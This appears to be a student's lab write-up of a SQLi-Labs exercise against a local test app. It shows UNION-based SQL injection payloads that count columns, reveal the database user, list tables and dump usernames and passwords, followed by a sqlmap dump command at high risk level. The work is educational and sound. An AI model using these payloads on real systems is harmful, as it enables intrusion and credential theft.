## Display the Login name and password for arbitrary user

<img width="516" height="271" alt="{C4E5B704-1DA6-434B-9087-DA1CDD780554}" src="https://github.com/user-attachments/assets/4d00a2c0-65b6-4201-962c-5dd631e7b3e1" />

`/?id=1-1`

## Error condition when number of columns are exceeded

<img width="854" height="274" alt="{ADA71B58-047C-4607-A199-46EE615824E0}" src="https://github.com/user-attachments/assets/6c066764-ab46-4607-b1b7-056fe780d49e" />

`/?id=-1’ union all select 1,2,3,4 --+` <br>
OR  <br>
`/?id=-1’ union all select null,null,null,null --+`

This is used to test how many columns are in the original query. By setting the id to something like `-1`, the original query usually returns no results, so any output we see comes from the injected UNION query.

The UNION ALL SELECT is then used to try different numbers of columns. If there is an error, it usually means the number of columns (or their types) does not match the original query. If there is no error, then the number of columns is likely correct.

Using numbers like `1,2,3,4`can help identify which columns are actually displayed on the page, while using `NULL` values is more reliable for avoiding type mismatch errors when testing the column count.

## A Union select that displays your own value for login name and password

<img width="857" height="286" alt="image" src="https://github.com/user-attachments/assets/eb660911-ea69-481e-974a-c6cd0e17a2c9" />
 
This is the same as bullet 2 except with a successful column guess.

## Another union that displays the mysql user and database

<img width="856" height="260" alt="{3CE3A9F2-5407-4F1E-B453-B915D62B7F0D}" src="https://github.com/user-attachments/assets/ac249ce6-70ab-4c87-9cfb-d6e7115e94e9" />
  
`/?id=-1’ union all select 1,user(),database() --+`  
OR  
`/?id=-1’ union all select null,user(),database() --+`

This is where I really figured out what we had to do. We need the correct amount of columns, but since we don’t see the 1st column we just need to fill it with dummy information. Anything after that is stuff we can exploit and get information from. 

## A union that dumps all the tables in the current database

<img width="953" height="330" alt="{DAAC92A1-132C-4034-B1B9-074FE40C84D0}" src="https://github.com/user-attachments/assets/5490c580-85fa-4443-9ecb-cc02ccee5082" />

`/?id=-1' UNION SELECT 1,2,GROUP_CONCAT(table_name) FROM information_schema.tables WHERE table_schema = database() --+`

So this section exploits the same `union select null,null` thing as the other deliverables. However we added a bunch of other stuff. 

`GROUP_CONCAT(table_name)` -> this changes the output of `table_name` to a single string separated by commas. We need this in this section because our output can only display one string at a time. `table_name` is just a variable for our output. 

`FROM information_schema.tables` \-\> is a standard SQL query used to access a virtual system table containing metadata about all tables and views within a database server. It enables users to list table names, schemas, types, and storage statistics.

`WHERE table_schema = database()` \-\> only query tables from the database you are currently in.

## A union that dumps all the usernames and passwords

<img width="962" height="405" alt="{25B842A8-8776-4694-8D59-E3C7B818238D}" src="https://github.com/user-attachments/assets/e9efdef7-4823-4d65-b6fd-ffe162c1afdc" />

Since we were able to get table names from the last deliverable we are able to search the users table with this command:

`/?id=-1' UNION SELECT 1,2,GROUP_CONCAT(username,':',password) FROM users --+`

## Sqlmap

<img width="556" height="310" alt="{F8F2D284-D0D1-41F6-9EA2-6A17FDC0E52C}" src="https://github.com/user-attachments/assets/af26806f-022c-4b13-aac7-e4bfe194683a" />

The command I used for this was:

`sqlmap -u “http://127.0.0.1:/Less-1?id=1” --level=2 --risk=3 -D security -T users --dump`

**`--level` (1-5):** Defines the number of checks/payloads performed. Default is 1, which tests only a few HTTP parameters. Level 3+ includes heavy SQL queries, `User-Agent`, `Referer`, and `Cookie` headers.  
**`--risk` (1-3):** Defines the risk of the SQL query. Default is 1\. Level 3 includes risky payloads (e.g., `UPDATE`, `DELETE` queries) that could destroy data.

`-D`: specifies the database

`-T`: specifies the table

`--dump`: Dumps the table
